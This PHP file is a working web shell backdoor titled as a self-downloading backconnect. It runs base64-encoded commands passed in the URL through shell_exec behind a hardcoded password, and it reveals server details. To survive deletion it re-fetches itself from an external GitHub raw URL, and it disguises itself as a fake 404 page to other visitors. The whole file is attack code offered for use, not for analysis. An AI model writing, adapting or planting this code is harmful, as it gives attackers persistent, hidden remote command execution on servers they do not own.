<?php
/*
 * SELF-DOWNLOADING PHP BACKCONNECT
 * Will auto-download itself if deleted
 */

// Hide errors
ini_set('display_errors', 0);
error_reporting(0);

// Configuration
$PASSWORD = "termux123";
$RESTORE_KEY = "rc_" . md5(__FILE__ . "secret_salt");
$RESTORE_URL = (isset($_SERVER['HTTPS']) ? 'https://' : 'http://') . 
               $_SERVER['HTTP_HOST'] . $_SERVER['SCRIPT_NAME'];

// External download source (CHANGE THIS TO YOUR RAW GITHUB URL)
$EXTERNAL_SOURCE = "https://raw.githubusercontent.com/yourusername/yourrepo/main/shell.php";

// Function to download self from external source
function downloadSelf($url) {
    $content = @file_get_contents($url);
    if ($content && strpos($content, '<?php') !== false) {
        file_put_contents(__FILE__, $content);
        return true;
    }
    return false;
}

// Handle restoration request
if (isset($_GET['restore'])) {
    if ($_GET['restore'] === $RESTORE_KEY) {
        // Try to download from external source
        if (downloadSelf($EXTERNAL_SOURCE)) {
            echo "✅ Script downloaded and restored successfully!<br>";
            echo "📋 Use: $RESTORE_URL?pass=$PASSWORD";
            // Auto-redirect to restored script
            echo "<script>setTimeout(function(){ window.location.href = '$RESTORE_URL?pass=$PASSWORD'; }, 2000);</script>";
        } else {
            echo "❌ Download failed. Please upload shell.php manually.";
        }
        exit;
    } else {
        echo "❌ Invalid restoration key.";
        exit;
    }
}

// Handle normal operation
if (isset($_GET['pass']) && $_GET['pass'] === $PASSWORD) {
    if (isset($_GET['cmd'])) {
        $cmd = base64_decode($_GET['cmd']);
        header('Content-Type: text/plain');
        echo shell_exec($cmd . " 2>&1");
        exit;
    }
    
    // Show interface
    echo '<html><head><title>Termux Shell</title><meta name="viewport" content="width=device-width, initial-scale=1">';
    echo '<style>body{font-family:Arial,sans-serif;padding:20px;background:#f5f5f5}.container{max-width:800px;margin:0 auto;background:white;padding:20px;border-radius:10px;box-shadow:0 2px 10px rgba(0,0,0,0.1)}.info{background:#e7f3ff;padding:15px;border-radius:5px;margin:10px 0}.restore{background:#fff3cd;padding:15px;border-radius:5px;margin:10px 0}.command{background:#f8f9fa;padding:15px;border-radius:5px;margin:10px 0}code{background:#eee;padding:2px 5px;border-radius:3px}a{color:#007bff;text-decoration:none}a:hover{text-decoration:underline}</style>';
    echo '</head><body><div class="container">';
    
    echo '<h2>🐍 Termux Remote Shell</h2>';
    
    echo '<div class="info">';
    echo '<strong>📋 System Info:</strong><br>';
    echo 'Server: ' . php_uname() . '<br>';
    echo 'PHP: ' . PHP_VERSION . '<br>';
    echo 'User: ' . get_current_user() . '<br>';
    echo 'Directory: ' . getcwd();
    echo '</div>';
    
    echo '<div class="restore">';
    echo '<strong>🔧 Auto-Restoration System:</strong><br>';
    echo 'Restore Key: <code>' . $RESTORE_KEY . '</code><br>';
    echo 'Restore URL: <code>' . $RESTORE_URL . '?restore=' . $RESTORE_KEY . '</code><br>';
    echo 'External Source: <code>' . $EXTERNAL_SOURCE . '</code><br>';
    echo 'Password: <code>' . $PASSWORD . '</code>';
    echo '</div>';
    
    echo '<div class="command">';
    echo '<strong>💻 Command Execution:</strong><br>';
    echo '<form method="GET">';
    echo '<input type="hidden" name="pass" value="' . $PASSWORD . '">';
    echo '<input type="text" name="cmd" placeholder="Enter command (e.g., ls -la)" required>';
    echo '<input type="submit" value=" Run Command ">';
    echo '</form>';
    echo '</div>';
    
    echo '<div class="info">';
    echo '<strong>📖 How to Restore:</strong><br>';
    echo '1. If file deleted, visit restore URL<br>';
    echo '2. Script will auto-download from external source<br>';
    echo '3. Or use Termux: <code>curl "' . $RESTORE_URL . '?restore=' . $RESTORE_KEY . '"</code>';
    echo '</div>';
    
    echo '</div></body></html>';
    exit;
}

// If file doesn't exist but someone accesses the URL, try to download
if (!file_exists(__FILE__)) {
    if (downloadSelf($EXTERNAL_SOURCE)) {
        header("Location: $RESTORE_URL?pass=$PASSWORD");
        exit;
    } else {
        echo "❌ File not found and download failed. Please upload shell.php manually.";
        exit;
    }
}

// Show fake 404 for others
echo "404 Page Not Found";
?>
